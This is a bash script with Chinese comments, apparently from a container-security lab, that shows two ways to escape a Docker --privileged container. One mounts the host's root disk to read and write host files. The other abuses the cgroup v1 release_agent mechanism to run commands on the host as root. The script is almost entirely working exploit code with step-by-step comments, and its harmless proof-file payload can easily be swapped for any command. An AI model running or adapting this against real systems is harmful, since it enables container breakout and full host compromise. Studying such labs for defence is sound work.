#!/usr/bin/env bash
# =============================================================================
# 场景1：--privileged 特权容器逃逸
# 演示两种技术：
#   1A) 直接挂载宿主根磁盘，读写宿主文件系统
#   1B) 利用 cgroup v1 release_agent 在宿主上执行任意命令
# 用法： sudo ./run.sh
# =============================================================================
set -euo pipefail
cd "$(dirname "$0")"
# shellcheck source=../../scripts/lib.sh
. ../../scripts/lib.sh

require_root
ensure_docker
ensure_image "$ALPINE_IMG"
plant_host_proof

DEV="$(host_root_dev)"
FS="$(host_root_fstype)"

# -----------------------------------------------------------------------------
step "场景1A：特权容器挂载宿主根磁盘 ($DEV, $FS)"
echo "触发命令： docker run --rm --privileged $ALPINE_IMG ..."
docker run --rm --privileged "$ALPINE_IMG" sh -c "
  echo '[容器内] id：'\$(id)
  echo '[容器内] 能直接看到宿主块设备（--privileged 关掉了 device cgroup 限制）：'
  ls -l $DEV
  mkdir -p /mnt/host
  mount -t $FS $DEV /mnt/host
  echo '[容器内] 已把宿主根磁盘挂到 /mnt/host，读取宿主标记文件：'
  cat /mnt/host${HOST_PROOF}
  echo 'escaped-via-privileged-mount-'\$(date +%s) > /mnt/host/root/escape_from_container.txt
  echo '[容器内] 已向宿主 /root 写入 escape_from_container.txt'
  umount /mnt/host
"
step "宿主侧验证（1A）"
if [ -f /root/escape_from_container.txt ]; then
  ok "宿主上出现了容器写入的文件： $(cat /root/escape_from_container.txt)"
else
  err "未发现逃逸文件（实验未成功？）"
fi

# -----------------------------------------------------------------------------
step "场景1B：特权容器 cgroup v1 release_agent 在宿主执行命令"
echo "触发命令： docker run --rm --privileged $ALPINE_IMG <release_agent 利用脚本>"
rm -f /root/release_agent_pwned.txt
docker run --rm --privileged "$ALPINE_IMG" sh -c '
set -e
# 1) 挂一个 cgroup v1 控制器（随便挑一个没人用的，如 rdma）
mkdir -p /tmp/cg
mount -t cgroup -o rdma cgroup /tmp/cg 2>/dev/null || mount -t cgroup -o memory cgroup /tmp/cg
mkdir -p /tmp/cg/x
# 2) 打开 notify_on_release：该 cgroup 最后一个进程退出时，内核会以宿主身份执行 release_agent
echo 1 > /tmp/cg/x/notify_on_release
# 3) 找到「容器 rootfs 在宿主上的真实路径」，这样写的脚本宿主才找得到
host_path=$(grep " / .*upperdir" /proc/self/mountinfo | sed "s/.*upperdir=\([^,]*\).*/\1/" | head -1)
echo "[容器内] 容器 rootfs 的宿主路径：$host_path"
# 4) 把 release_agent 指向宿主可见的脚本路径
echo "$host_path/cmd" > /tmp/cg/release_agent
# 5) 写好「要在宿主上执行」的脚本
printf "#!/bin/sh\necho release_agent-exec-on-\$(hostname)-\$(date +%%s) > /root/release_agent_pwned.txt\n" > /cmd
chmod +x /cmd
# 6) 触发：把一个进程加入 cgroup 再立刻退出，内核即调用 release_agent
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"
sleep 1
echo "[容器内] 已触发 release_agent（命令将以宿主身份执行）"
'
sleep 1
step "宿主侧验证（1B）"
if [ -f /root/release_agent_pwned.txt ]; then
  ok "release_agent 以宿主身份执行成功： $(cat /root/release_agent_pwned.txt)"
else
  err "release_agent 未触发（不同内核/cgroup 配置下可能需调整）"
fi

echo
warn "实验完成。运行 ../../scripts/cleanup.sh 清理证据文件。"
